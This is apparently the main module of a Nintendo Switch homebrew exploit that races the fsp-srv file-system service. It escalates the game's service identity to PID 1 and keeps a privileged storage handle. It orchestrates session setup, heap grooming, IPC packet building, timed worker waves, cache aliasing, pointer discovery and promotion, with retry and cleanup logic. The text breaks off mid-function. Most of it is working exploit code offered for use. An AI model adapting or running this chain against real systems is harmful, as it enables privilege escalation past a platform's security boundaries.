/*
 * Promote the game's fsp-srv identity to PID 1, prove that User content storage
 * opens, and keep the promoted session reachable as `globalThis.fspSrv`.
 *
 * README.md covers usage. HOW_IT_WORKS.md walks the exploit itself.
 */

import coreRuntime, {waitMs} from "./core/runtime.mjs";
import {advanceShotPlan, classifyShotVerdict, createFspIdentityConfig, DEFAULT_TRIGGER_DELAY_NS,
    nextShotStreak, planAimLadder, planNextAttemptConfig,
    deriveMarkerOffset, LOG_RELAY_HOST, LOG_RELAY_PORT,
    planShotComposition, VERBOSE_LOGGING} from "./core/config.mjs";
import {
    borrowRawThreadScheduling,
    openFspSessions,
    createScratchTree,
    openStorageAndClones,
    openTriggerHandles,
    allocatePacketBuffers,
    buildIpcRequests,
    checkPathPair,
    applyCmifContexts,
    prepareWaveInfrastructure
} from "./core/steps/setup.mjs";
import {
    prepareCandidateStorage,
    prepareDirectAliasState,
    installDirectPin,
    installCacheAlias,
    openPrePinConditioning
} from "./core/steps/alias.mjs";
import {cleanupRegimeDrain, runRegimeGate} from "./core/steps/regime.mjs";
import {
    prepareReleaseNeighbors,
    captureReleaseBaseline,
    releaseNeighborsAndFindPointers,
    qualifyAddressPlan
} from "./core/steps/discovery.mjs";
import {
    retireCandidateCacheAndClose,
    cleanupScratchAndHandles,
    runHoleCleanupHandler,
    formatUnsafeState
} from "./core/steps/cleanup.mjs";
import {createFspIdentityHelpers} from "./core/helpers/index.mjs";
import {canSafelyRetryAttempt, isSafeToRestartAfterFailure} from "./core/helpers/safety-verdict.mjs";
import {runPromotionStep} from "./core/steps/promotion.mjs";
import {releaseClassPageBursts} from "./core/helpers/class-page.mjs";
import {
    formatAddressResults,
    formatAliasInstallResult,
    formatAliasPrefixProbe,
    formatAliasReadbackVerdict,
    formatAliasResult,
    formatAliasTiming,
    formatClassPageBurstSummary,
    formatCleanupResult,
    formatCode,
    formatFailureSuffix,
    formatPromotionPidSummary,
    formatPromotionResult,
    formatPromotionUserTestSummary,
    formatRetirementResult,
    formatRunFailureSummary,
    formatStorageReadProtocol,
    formatAttemptStateLine,
    formatRegimeLine,
    formatHeapCounter,
    formatOpenFootprint,
    heapCounterAt
} from "./core/log-format.mjs";
import {
    setVerboseLogging,
    isVerboseLogging,
    log,
    logMilestone,
    verboseLog
} from "./core/logger.mjs";
import {
    clearVisualLog,
    installRunInputControls,
    installLoaderLogPatch
} from "./core/visuals.mjs";

const {
    TICK_CALIBRATION_KEEP_WITHIN,
    beginAllocationTracking,
    calibrateSystemTickFrequency,
    checkWindow,
    endAllocationTracking,
    extractRoleTimings,
    formatTickHz,
    freeTrackedAllocations,
    readAllocationCounters,
} = coreRuntime;

/*
 * Attempts a production run may spend: one per burst entry. The sweep is six sizes (0 to 5 pages
 * held, runs of two to seven pages). A run that reads six full shorts has proven Z >= 8, where
 * the calibrated aim cannot reach.
 */
const BASE_ATTEMPTS = 6;
const RETRY_PAUSE_MS = 100;

// ----- Entry point -----

export async function run() {
    /*
     * Built first: it decides whether the log panel is installed, and the patch has to be in
     * place before the first line the run writes.
     */
    const defaultTimingConfig = createFspIdentityConfig();

    installLoaderLogPatch({overlay: defaultTimingConfig.LOG_VISUAL_OVERLAY !== false});

    let logRelay = null;
    let previousLog = null;

    /*
     * The build injects the PC address when the run passes `--relay <pc-ip>`; the config value
     * is the fallback for a bundle built without one. A host is the whole switch, so nothing
     * separate can enable a relay that has no address to send to.
     */
    const relayHost = globalThis.__CIVSWITCHFS_RELAY_HOST__ || LOG_RELAY_HOST;
    const relayPort = globalThis.__CIVSWITCHFS_RELAY_PORT__ || LOG_RELAY_PORT;

    if (relayHost) {
        logRelay = openLogRelay(relayHost, relayPort);

        if (logRelay) {
            sendLogRelay(logRelay, "[relay] connected");

            previousLog = globalThis.log;
            const relayLog = function (...args) {
                sendLogRelay(logRelay, String(args[0]));
                return previousLog.apply(this, args);
            };
            relayLog.clear = previousLog.clear;
            relayLog.requestFrame = previousLog.requestFrame;
            globalThis.log = relayLog;
        }
    }

    const previousVerboseLogging = setVerboseLogging(VERBOSE_LOGGING || logRelay !== null ||
    globalThis.__CIVSWITCHFS_FORCE_VERBOSE__ === true);
    const runControl = {
        stopRequested: false,
        stopLogPromise: Promise.resolve(),
        verbosityLogPromise: Promise.resolve(),
        currentAttempt: 0,
        /*
         * The index every per-attempt schedule reads. It equals `currentAttempt` until a hit is
         * replayed, which holds it while the attempt number grows, so the retry fires the same
         * burst, floors, marker and warm-up as the attempt that proved the geometry.
         */
        configAttempt: 1,
        replayIndex: 0,
        replayTotal: 0,
        runStartedAt: null,
        /* The pin cost a wave measured, kept across attempts because it is a build property. */
        pinCostReference: null,
        /* The safe shot plan, resolved once per run; null keeps the calibrated aim. */
        shotPlan: null,
        /* The attempt that ended the loop, read once after it returns for the run summary. */
        lastAttemptResult: null
    };
    let inputControls = null;
    const runTotals = {
        aliasAttempts: 0,
        aliasConfirmed: 0,
        aliasOriginal: 0,
        aliasDisplaced: 0,
        aliasReadbackFailed: 0,
        aliasHitBursts: [],
        addressAttempts: 0,
        addressQualified: 0,
        pidPromotionVerified: 0,
        wavesAttempts: 0,
        wavesPin: 0,
        wavesCopy: 0
    };

    try {
        inputControls = installRunInputControls({
            onToggleVerbose() {
                const enabled = !isVerboseLogging();
                setVerboseLogging(enabled);
                let message;

                if (enabled) {
                    message = "Verbose logging enabled (controller Y switches to normal).";
                } else {
                    message = "Normal logging enabled.";
                }

                queueVerbosityMessage(runControl, message);
            },
            onStop() {
                if (runControl.stopRequested) {
                    return;
                }

                runControl.stopRequested = true;
                runControl.stopLogPromise = log("B/cancel pressed: stop requested. The current wave, if any, will finish; no further waves or attempts will launch.")
                    .catch(() => {});
            }
        });

        await log("==========================\n" +
            "MCSwitchFS by CanadaBry\n" +
            "based on CivSwitchFS by Nerisma\n" +
            "Thanks to Nerisma, Slapah, Pepsipu, Kurumuz, Alula and Solanum\n" +
            "==========================");

        /*
         * Measure the tick rate before any wave, because every span the gates compare is
         * converted with it. Two lines of log and 30 ms of sleep buy a build-independent
         * definition of "300 microseconds". The calibration itself runs on every run; only its
         * line moves to verbose.
         */
        const tickCalibration = calibrateSystemTickFrequency();
        const tickCalibrationMessage = formatTickCalibration(tickCalibration);

        /*
         * Everything below describes the run, not what the run found: the logging mode, the tick
         * rate the gates converted with, the run's name and its settings. A production run keeps
         * them off the screen so the first attempt starts four lines higher; a bench, a relayed run
         * and a verbose run keep writing them, and those are the logs read weeks later
         * (`RUN_INTENT`, `tools/analyse-runs.mjs`).
         */
        if (isVerboseLogging()) {
            await verboseLog("Verbose logging is on (controller Y toggles the mode).");
            await verboseLog(tickCalibrationMessage);

            for (const contextLine of formatRunContext(defaultTimingConfig)) {
                await verboseLog(contextLine);
            }
        } else if (!tickCalibration.ok) {
            /*
             * A run that measured no usable rate keeps the built-in one, and every timing gate then
             * compares spans converted with a rate this build may not have. That anomaly belongs on
             * screen even when the rest of the run is quiet.
             */
            await log(tickCalibrationMessage);
        }

        const regimeGate = await runRegimeGate({config: defaultTimingConfig});

        if (!regimeGate.ok) {
            await log("REGIME GATE: setup failure (" + String(regimeGate.error) +
                "), the run stops before any attempt.");
            return;
        }

        await log("Starting attempts.");

        await runAttemptLoop({defaultTimingConfig, runControl, runTotals});

        /* The gate's drain files go back only here, after the attempts: deleting them inside the
         * gate would feed the next cycle's create through the deferred returns, which is the
         * recycling the monotonic cycle exists to avoid. */
        await cleanupRegimeDrain({config: defaultTimingConfig});
        await logRunFailureSummary({runControl, runTotals});
    } catch (error) {
        await log("Unexpected error. Checking cleanup status.");

        if (isVerboseLogging()) {
            await verboseLog("Workflow error: " + String(error?.message || error));
        }
    } finally {
        await waitMs(0);
        try {
            await runControl.verbosityLogPromise;

            if (runControl.stopRequested) {
                await runControl.stopLogPromise;
            }
        } finally {
            inputControls?.clearRunActions?.();
            inputControls?.dispose?.();
            setVerboseLogging(previousVerboseLogging);

            if (previousLog) {
                globalThis.log = previousLog;
            }

            closeLogRelay(logRelay);
        }
    }
}

// ----- Attempt retry loop -----

/** Run attempts until one succeeds, the state turns unsafe, the user stops the run, or the retry limit is reached. */
async function runAttemptLoop({defaultTimingConfig, runControl, runTotals}) {
    let attemptLimit = BASE_ATTEMPTS;
    const hitReplayAttempts = Number.isInteger(defaultTimingConfig.HIT_REPLAY_ATTEMPTS) &&
        defaultTimingConfig.HIT_REPLAY_ATTEMPTS > 0 ? defaultTimingConfig.HIT_REPLAY_ATTEMPTS : 0;

    /*
     * The index every per-attempt schedule reads, and the replays still owed at it. Only a full
     * short advances it: a hit holds (the run is exactly the dose, so the next page charged is
     * the over-carve) and so does an attempt that read no usable verdict
     * (`planNextAttemptConfig`).
     */
    let configAttempt = 1;
    let replaysLeft = 0;
    let replayArmed = false;

    for (let attempt = 1; attempt <= attemptLimit; attempt++) {
        if (runControl.stopRequested) {
            return;
        }

        if (runControl.runStartedAt === null) {
            runControl.runStartedAt = Date.now();
        }

        await logMilestone("======== ATTEMPT " + attempt + " ========");

        runControl.currentAttempt = attempt;
        runControl.configAttempt = configAttempt;
        runControl.replayIndex = 0;
        runControl.replayTotal = 0;

        if (replaysLeft > 0) {
            runControl.replayIndex = hitReplayAttempts - replaysLeft + 1;
            runControl.replayTotal = hitReplayAttempts;
        }

        if (isVerboseLogging()) {
            await verboseLog("Cache floors: window=0x" +
                defaultTimingConfig.WINDOW_MINIMUM_CACHE_HELD.toString(16) +
                " · field=0x" + defaultTimingConfig.FIELD_MINIMUM_CACHE_HELD.toString(16));
        }

        if (runControl.stopRequested) {
            return;
        }

        const result = await runTrackedAttempt(runControl);

        runControl.lastAttemptResult = result;
        accumulateRunTotals(runTotals, result);

        if (runControl.stopRequested || result.stoppedByUser) {
            await logSafeRestartStatus(result);
            return;
        }

        if (result.permissionProven) {
            if (result.promotionRestored && result.safeToRetry) {
                await log("Attempt complete.");
            }

            await logSafeRestartStatus(result);
            return;
        }

        if (!result.safeToRetry) {
            return;
        }

        /*
         * The verdict is what the sweep is allowed to rest on, so it is read once and names its
         * own limits: only a short whose copy ran every step authorises one more held page.
         */
        const verdict = classifyShotVerdict({state: result.aliasReadbackState,
            miss: result.aliasReadbackMiss});
        const copyComplete = Number(result.aliasStepsExpected) > 0 &&
            Number(result.aliasStepsCompleted) === Number(result.aliasStepsExpected);
        /*
         * The dose is the other half of the proof. Under-delivery lands the buffer farther from
         * the array, so a short read with a partial dose says the dose was small, not that the run
         * is big. One wave that carried the full dose is enough to make the readback speak.
         */
        const doseProof = Number(result.doseFullWaves) > 0;
        /*
         * A hit whose address stage ran and failed is replayed instead of advancing the sweep:
         * the readback proved the geometry, and the address miss does not refute it. A blind
         * search says the same thing one stage earlier (ALIAS-48): the hit is proven, the miss
         * is downstream of it. The quota is armed once per run, so a boot where the address
         * stage never qualifies still ends on its attempt limit instead of replaying forever.
         */
        const hitNeedsReplay = verdict === "hit" &&
            (result.searchBlind === true ||
                (result.addressAttempted === true && result.addressQualified !== true));
        const replayPlan = planNextAttemptConfig({configAttempt, replaysLeft, hitNeedsReplay,
            replayLimit: replayArmed ? 0 : hitReplayAttempts, verdict, copyComplete, doseProof});

        if (replayPlan.armed) {
            const reason = result.addressFailureReason
                ? " (" + String(result.addressFailureReason).replace(/-/g, " ") + ")" : "";

            attemptLimit += hitReplayAttempts;
            replayArmed = true;
            await log("Safe shot hit, but the address stage was not qualified" + reason +
                ": the shot proved the geometry, so the next " + hitReplayAttempts +
                " attempts replay the same configuration instead of moving to the next one.");
        } else if (replayPlan.configAttempt === configAttempt) {
            /*
             * Name every hold. A sweep that stops climbing looks like a struck attempt in the
             * log, and the reason is the whole safety argument of the burst arm.
             */
            if (verdict === "hit") {
                await log("Safe shot hit: the sweep holds configuration " + configAttempt +
                    " because the hit landed when the run was exactly the dose, and one more held page would be the over-carve.");
            } else if (verdict !== "short") {
                await log("Attempt read no usable verdict (" + verdict + " · copy-steps=" +
                    Number(result.aliasStepsCompleted || 0) + "/" +
                    Number(result.aliasStepsExpected || 0) + "), so the sweep holds configuration " +
                    configAttempt + " instead of charging another page on it.");
            } else if (doseProof !== true) {
                await log("Safe shot read short, but no copy wave carried the full dose (0 of " +
                    Number(result.doseWaves || 0) + " waves), so the sweep holds configuration " +
                    configAttempt + " instead of charging a page on a short that only proves the dose was small.");
            } else {
                await log("Safe shot read short, but the copy stopped at " +
                    Number(result.aliasStepsCompleted || 0) + "/" +
                    Number(result.aliasStepsExpected || 0) + " steps, so the sweep holds configuration " +
                    configAttempt + " instead of charging another page on an incomplete proof.");
            }
        }

        configAttempt = replayPlan.configAttempt;
        replaysLeft = replayPlan.replaysLeft;

        /*
         * The safe shot plan decides here, before the readback-failure accounting: a rung is
         * safe on its own, so the plan only moves on after a verdict that proved the array
         * intact, and it stops on anything else. A damaged array must never be followed by a
         * longer aim, which is the whole reason the plan exists.
         */
        const shotDecision = decideNextShot(runControl, result);

        if (shotDecision?.action === "abort" || shotDecision?.action === "stop") {
            await log(shotDecision.message);
            await logSafeRestartStatus(result);
            return;
        }

        if (shotDecision?.action === "advance" && attempt === attemptLimit) {
            await log("Safe shot read back short on the run's last attempt: the array is intact, " +
                "but the attempt budget ends here, so no longer aim is fired.");
        } else if (shotDecision?.action === "advance" || shotDecision?.action === "hold") {
            await log(shotDecision.message);
        }

        /*
         * A displaced readback is the one proof that the aim was longer than the distance: the
         * marker landed inside the array and the corridor already rewrote its first bytes. The
         * next attempt would aim the same longer shot into a corrupted slab, so the run stops
         * here instead of adding damage to a heap that is no longer the calibrated one.
         */
        if (result.aliasReadbackState === "displaced" &&
            defaultTimingConfig.STOP_ON_DISPLACED_READBACK === true) {
            await log("The readback found the marker inside the descriptor array: this aim was longer than the distance, so the copy already rewrote the array. Stopping instead of shooting the same shot again.");
            await log("State is safe to restart, but the heap is no longer the calibrated one: reboot the console hard (hold power 15 seconds) before the next run.");
            await logSafeRestartStatus(result);
            return;
        }

        if (attempt === attemptLimit) {
            await log(formatRetryLimitSummary(attempt));
            await logSafeRestartStatus(result);
            return;
        }

        await waitMs(RETRY_PAUSE_MS);
    }
}

function accumulateRunTotals(runTotals, result) {
    if (result.aliasAttempted) {
        runTotals.aliasAttempts++;
    }

    if (result.aliasReadbackState === "aliased") {
        runTotals.aliasConfirmed++;

        if (Number.isSafeInteger(result.burstPages) && result.burstPages >= 0) {
            runTotals.aliasHitBursts.push(result.burstPages);
        }
    } else if (result.aliasReadbackState === "original") {
        runTotals.aliasOriginal++;
    } else if (result.aliasReadbackState === "displaced") {
        runTotals.aliasDisplaced++;
    } else if (result.aliasReadbackState) {
        runTotals.aliasReadbackFailed++;
    }

    if (result.addressAttempted === true) {
        runTotals.addressAttempts++;
    }

    if (result.addressAttempted === true && result.addressQualified === true) {
        runTotals.addressQualified++;
    }

    if (result.pidPromotionVerified === true) {
        runTotals.pidPromotionVerified++;
    }

    if (result.pinWaves || result.copyWaves) {
        runTotals.wavesAttempts++;
        runTotals.wavesPin += result.pinWaves || 0;
        runTotals.wavesCopy += result.copyWaves || 0;
    }
}

// ----- Attempt execution -----

/**
 * Print the one-line run summary after the loop, when the last attempt is the failure that
 * ended it. A success already printed its proof, a stop belongs to the operator, a bench
 * prints its own summary, and verbose mode already carries the per-attempt detail.
 */
async function logRunFailureSummary({runControl, runTotals}) {
    const lastAttempt = runControl.lastAttemptResult;
    const summarize = Boolean(lastAttempt &&
        lastAttempt.permissionProven !== true &&
        lastAttempt.stoppedByUser !== true &&
        runControl.stopRequested !== true &&
        !isVerboseLogging());

    if (!summarize) {
        return;
    }

    const summary = formatRunFailureSummary(runTotals, lastAttempt, runControl.currentAttempt);

    if (summary) {
        await log(summary);
    }
}

async function runTrackedAttempt(runControl = null) {
    coreRuntime.resetStorageReadProtocol();

    const attemptState = createAttemptState();

    /* The loop decides the replay; the attempt line has to say which sample this was. */
    attemptState.replayIndex = runControl?.replayIndex || 0;
    attemptState.replayTotal = runControl?.replayTotal || 0;

    const tracker = beginAllocationTracking();

    if (!tracker) {
        await log("Could not start an attempt. Stopping.");
        return attemptState;
    }

    let trackingEnded = false;
    let executionError = null;

    try {
        await runPayload(attemptState, runControl);
    } catch (error) {
        let errorName = "";

        if (error?.name && error.name !== "Error") {
            errorName = error.name + ": ";
        }

        executionError = errorName + String(error?.message || error);
        await log("Attempt failed: " + executionError + "; checking cleanup.");

        if (isVerboseLogging()) {
            await verboseLog("Attempt error: " + executionError);
        }
    } finally {
        try {
            await beginCleanupLog(attemptState);
            await thawThreadFreeze(attemptState, "attempt cleanup");
            await releaseHeldClassPages(attemptState, "attempt cleanup");
            await runHoleCleanupHandler(attemptState);
        } catch (error) {
            executionError = executionError ||
                "independent /hole cleanup threw: " +
                String(error?.message || error);

            if (isVerboseLogging()) {
                await verboseLog("Cleanup error: " + executionError);
            }
        } finally {
            trackingEnded = endAllocationTracking(tracker);
        }
    }

    const nativeMemory = releaseTrackedAttemptMemory(attemptState, tracker, trackingEnded);
    attemptState.safeToRetry = canSafelyRetryAttempt(attemptState, trackingEnded, nativeMemory);

    const attemptStatusMessage = createAttemptStatusMessage(attemptState, executionError, trackingEnded);

    if (attemptStatusMessage) {
        await logMilestone(attemptStatusMessage);
    }

    await log(formatAttemptStateLine(attemptState, runControl?.currentAttempt));
    await log(formatRegimeLine(attemptState));

    const storageProtocol = coreRuntime.STORAGE_READ_PROTOCOL;

    if (isVerboseLogging()) {
        await verboseLog(formatStorageReadProtocol(storageProtocol));
    } else if (Number(storageProtocol?.missing) > 0) {
        await log("IPC PROTOCOL: " + Number(storageProtocol.missing) +
            " storage read replies were missing the SFCO header.");
    }

    // A retained promotion keeps its endpoint active on purpose.
    if (!attemptState.promotionRetained &&
        attemptState.retainedEndpointActive &&
        !attemptState.cacheRetirementVerified) {
        await log(formatUnsafeState("Retained endpoint is active and cache retirement failed."));
    }

    if (executionError) {
        if (isVerboseLogging()) {
            await verboseLog("Attempt ended after an error; retry checks are incomplete.");
        }
    }

    const completedWithCleanSession = Boolean(!executionError &&
        attemptState.permissionProven &&
        attemptState.promotionRetained &&
        attemptState.lightCleanupVerified &&
        attemptState.holeCleanupVerified &&
        trackingEnded);

    if (completedWithCleanSession) {
        await clearVisualLog();
        const elapsedSeconds = ((Date.now() - runControl?.runStartedAt) / 1000).toFixed(1);
        await log("You just Civ Sevened your machine in " + elapsedSeconds + " s" +
            formatBurstNote(attemptState) + ", congrats!");
        await log("Cleanup verified: the god fsp-srv handle and its storage remain.");
    }

    return attemptState;
}

// ----- Single attempt pipeline -----

/**
 * Run one attempt in the production order: FSP resources and workers, direct
 * pin qualification, candidate storage, cache alias, discovery and PID 1 promotion.
 *
 * Every phase shares one `ctx`, which carries each handle and endpoint forward
 * and records how much cleanup the attempt already owes when a phase gives up.
 */
async function runPayload(attemptState, runControl = null) {
    /*
     * Every per-attempt schedule reads the configuration index, not the attempt number: a replay
     * holds the index, so the retry rebuilds the same burst, floors, marker and warm-up as the
     * attempt that proved the geometry.
     */
    const scheduleAttempt = runControl?.configAttempt || 1;
    const shotPlan = resolveShotPlan(runControl);
    const shot = currentShot(shotPlan);
    const config = createFspIdentityConfig({shot, attempt: scheduleAttempt});

    if (!Number.isSafeInteger(attemptState.markerOffset)) {
        attemptState.markerOffset = resolveMarkerOffset(config, scheduleAttempt);
    }

    attemptState.shotRung = shot ? {index: shotPlan.index, total: shotPlan.shots.length,
        runPages: shot.runPages, guardCount: shot.guardCount, guardRoles: shot.guardRoles,
        payloadBytes: shot.payloadBytes, aim: shot.aim} : null;
    /*
     * The burst count this attempt is about to hold, so the line that carries the verdict also
     * carries the run size it was tried on. `null` keeps the token off a disarmed run.
     */
    attemptState.burstPages = config.BURST_PAGE_SCHEDULE.length ? config.CLASS_PAGE_BURST_PAGES : null;

    if (shot) {
        await logMilestone(formatShotRung(shot, shotPlan));
    }

    /*
     * A pin cost an earlier attempt measured is a build property, so it carries over: the
     * second attempt does not have to re-learn what the first one proved.
     */
    const learnedPinCost = Number(runControl?.pinCostReference);

    if (Number.isSafeInteger(learnedPinCost) && learnedPinCost > 0) {
        config.PINNING_ALLOCATION_BYTES = learnedPinCost;
        config.PINNING_COST_LOCKED = true;
    }

    /* `buildPlans` bakes the trigger delay into the worker's steps. */
    config.TRIGGER_DELAY_NS = DEFAULT_TRIGGER_DELAY_NS;
    attemptState.triggerDelayUs = Math.round(config.TRIGGER_DELAY_NS / 1000);

    if (isVerboseLogging()) {
        await verboseLog("Trigger delay: " + attemptState.triggerDelayUs + "µs after the guard signal.");
    }

    const helpers = createFspIdentityHelpers({
        optimizeRootCandidateScan: true,
        collectRootScanTiming: true
    });

    if (typeof checkWindow !== "function" ||
        typeof extractRoleTimings !== "function") {
        await log("Timing support is unavailable. Stopping.");
        return;
    }

    const ctx = createAttemptContext({attemptState, config, helpers, runControl});
    const resources = await prepareFileSystemResources(ctx);

    if (!resources.ok) {
        return;
    }

    try {
        await runGuardedPhases(ctx);
    } finally {
        if (!ctx.cleanupAttempted) {
            await stopWithCleanup(ctx, {
                reason: "Workflow exited before its planned cleanup; attempting guarded cleanup.",
                workerStateSafe: ctx.workerStateSafe,
                domainSession: ctx.handles.domainSession || null
            });
        }
    }
}

/**
 * The phases that allocate workers and buffers. Each returns true to keep the
 * pipeline running, or false after cleaning up whatever it had already done.
 */
async function runGuardedPhases(ctx) {
    if (ctx.config.FREEZE_GAME_THREADS === true && ctx.config.FREEZE_AT === "start") {
        await applyThreadFreeze(ctx);
    }

    if (!await openStorageAndWorkers(ctx)) {
        return;
    }

    const prePinResult = await openPrePinConditioning({
        config: ctx.config,
        pktBuf: ctx.pktBuf,
        rootSession: ctx.handles.rootSession
    });

    if (!prePinResult.ok) {
        await log("Pre-pin conditioning failed.");
        return;
    }

    ctx.handles.prePinGroups = prePinResult.groups || [];

    if (!await prepareDirectPinPhase(ctx)) {
        return;
    }

    if (!await prepareCandidatePhase(ctx)) {
        return;
    }

    if (!await installAliasPhase(ctx, ctx.directAliasState)) {
        return;
    }

    if (!await runPointerSearchPhase(ctx)) {
        return;
    }

    if (!await qualifyAddressPhase(ctx)) {
        return;
    }

    if (!await promotePidOne(ctx)) {
        return;
    }

    await retireAndRunFinalCleanup(ctx);
}

// ----- Pipeline phases -----

/**
 * S1 to S3 plus the heap baseline: everything an attempt needs before any worker
 * exists. Most failures here return `{ok: false}` and let the caller finish the
 * attempt. The one path that opened a session without cleanup access closes the
 * handles it holds first.
 */
async function prepareFileSystemResources(ctx) {
    const {attemptState, config, helpers} = ctx;

    await log("Preparing file-system access and save data...");

    const schedulingResult = await borrowRawThreadScheduling();

    if (!schedulingResult?.ok) {
        await log("Could not prepare worker scheduling.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(schedulingResult));
        }

        return {ok: false};
    }

    ctx.rawScheduling = schedulingResult.rawScheduling;

    const sessionSetup = await openFspSessions({helpers});

    if (!sessionSetup?.ok) {
        await log("Could not open the required file systems.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(sessionSetup));
        }

        return {ok: false};
    }

    const sessionHandles = {...sessionSetup.handles,
        preserveTemporaryHandleForCleanup: true};

    Object.assign(ctx.handles, sessionHandles);
    ctx.pktBuf = sessionSetup.pktBuf;
    attemptState.holeCleanupHandle = ctx.handles.temporaryHandle || 0;

    if (!attemptState.holeCleanupHandle) {
        await log("Cleanup access is unavailable. Stopping safely.");
        await beginCleanupLog(attemptState);
        helpers.cleanup(ctx.handles);
        return {ok: false};
    }

    ctx.heapBaseline = readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    ctx.attemptState.baselineVector = ctx.heapBaseline;
    await logHeapBaseline(ctx.heapBaseline);

    const scratch = await createScratchTree({
        config, helpers,
        savedHandle: ctx.handles.savedHandle,
        temporaryHandle: ctx.handles.temporaryHandle,
        handleResources: ctx.handles
    });

    if (!scratch?.ok) {
        await log("Could not prepare temporary save data.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(scratch));
        }

        return {ok: false};
    }

    ctx.scratch = scratch;
    return {ok: true};
}

/**
 * S4 to S10: storage handles, IPC packets and the wave infrastructure. This is
 * also the exploit's allocation order, so moving one call changes the heap shape
 * the race depends on.
 */
async function openStorageAndWorkers(ctx) {
    const {config, helpers, handles, scratch} = ctx;

    /*
     * A guard borrowed from a path slot needs its own save clone: those slots hold root
     * clones, and a rename there is refused before it reaches the save directory.
     */
    const borrowedGuards = (config.GUARD_ROLES || [])
        .filter(role => role >= 2 && role <= 5).length;
    const storageSetup = await openStorageAndClones({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        handleResources: handles,
        extraSaveClones: borrowedGuards
    });

    if (!storageSetup?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare storage access.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(storageSetup));
        }

        return false;
    }

    Object.assign(handles, storageSetup);

    const triggerSetup = await openTriggerHandles({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        savedHandle: handles.savedHandle,
        temporaryHandle: handles.temporaryHandle,
        handleResources: handles
    });

    if (!triggerSetup?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare file handles.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(triggerSetup));
        }

        return false;
    }

    Object.assign(handles, triggerSetup);

    await logMilestone("File-system access and save data are ready.");
    await log("Preparing workers...");

    const buffers = allocatePacketBuffers({
        SCRATCH_DIR: scratch.SCRATCH_DIR,
        canaryPath: scratch.canaryPath
    });

    if (!buffers?.ok) {
        await log("Could not prepare worker buffers.");
        return false;
    }

    ctx.buffers = buffers;
    ctx.renamePathBuffers = {
        fillerSource: {address: buffers.fillerBuf0, size: 16,
            expected: buffers.fillerSrc},
        fillerDestination: {address: buffers.fillerBuf1, size: 0x7F0,
            expected: buffers.fillerDst},
        guardSource: {address: buffers.guardBuf0, size: 0x301,
            expected: buffers.guardPath},
        guardDestination: {address: buffers.guardBuf1, size: 0x301,
            expected: buffers.guardPathC}
    };

    const packets = buildIpcRequests({
        config,
        canaryBufMem: buffers.canaryBufMem,
        canaryPath: scratch.canaryPath,
        fillerBuf0: buffers.fillerBuf0,
        fillerBuf1: buffers.fillerBuf1,
        fragmentBufs: buffers.fragmentBufs,
        guardBuf0: buffers.guardBuf0,
        guardBuf1: buffers.guardBuf1,
        triggerBuf: buffers.triggerBuf
    });

    if (!packets?.ok) {
        await log("Could not prepare worker requests.");
        return false;
    }

    ctx.packets = packets;

    const pathPair = await checkPathPair({
        config, helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        fillerDst: buffers.fillerDst, fillerSrc: buffers.fillerSrc,
        guardPath: buffers.guardPath, guardPathC: buffers.guardPathC,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        handleResources: handles
    });

    if (!pathPair?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare auxiliary storage.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(pathPair));
        }

        return false;
    }

    Object.assign(handles, pathPair);

    const cmifSetup = applyCmifContexts({
        REQ: packets.REQ, clearPkt: packets.clearPkt,
        pinPkt: packets.pinPkt, prePkt: packets.prePkt
    });

    if (!cmifSetup?.ok) {
        await log("Could not prepare worker requests.");
        return false;
    }

    const waveInfrastructure = await prepareWaveInfrastructure({
        config, helpers, REQ: packets.REQ,
        clearPkt: packets.clearPkt, pinPkt: packets.pinPkt,
        prePkt: packets.prePkt, rootClones: handles.rootClones,
        saveClones: handles.saveClones,
        rootSession: handles.rootSession,
        storageHandle: handles.storageHandle,
        triggerBuf: buffers.triggerBuf,
        triggerHandle: handles.triggerHandle
    });

    if (!waveInfrastructure?.ok) {
        await log("Could not start the workers.");
        return false;
    }

    ctx.waves = waveInfrastructure;
    await logMilestone("Workers are ready.");
    return true;
}

/** S13: open the candidate storage and read it back before a single copy wave runs. */
async function prepareCandidatePhase(ctx) {
    const {config, handles} = ctx;

    await log("Preparing candidate storage...");

    const candidateReady = true;
    const workerStateSafe = ctx.workerStateSafe === true;

    const candidate = await prepareCandidateStorage({
        config, helpers: ctx.helpers,
        candidateReady,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        storageHandle: handles.storageHandle,
        workerStateSafe
    });

    ctx.candidate = candidate;

    /*
     * Both traces were read to print the verbose OPEN lines; keeping them costs no IPC and
     * lets the regime line report what the two opens did to the pool in one place.
     */
    ctx.attemptState.candidateOpenCounters = candidate?.openCounters || null;
    ctx.attemptState.baselinesOpenCounters = candidate?.baselinesCounters || null;

    await logMilestone(createCandidateStorageMessage(candidate));

    if (isVerboseLogging()) {
        await verboseLog("Candidate storage: " +
            (candidate?.failureReason || "verified") + " · allocation=" +
            formatHeapDelta(candidate?.allocationCost ?? null));
    }

    if (candidate?.openCounters) {
        if (isVerboseLogging()) {
            await verboseLog("OPEN: label=candidate" +
                formatOpenFootprint(candidate.openCounters.before, candidate.openCounters.after));
        }
    }

    if (candidate?.baselinesCounters) {
        if (isVerboseLogging()) {
            await verboseLog("OPEN: label=readback-baselines" +
                formatOpenFootprint(candidate.baselinesCounters.before, candidate.baselinesCounters.after));
        }
    }

    handles.candidateHandle = candidate?.candidateHandle || 0;

    if (!isCandidateStorageSetupUnqualified(candidate)) {
        return true;
    }

    await stopWithCleanup(ctx, {
        reason: "Candidate storage is not fully qualified; skipping cache alias and later phases.",
        workerStateSafe
    });
    return false;
}

/**
 * The candidate cache entry must be allocated after the qualified pin, so this phase creates the
 * pin first and the copy waves reuse it.
 */
async function prepareDirectPinPhase(ctx) {
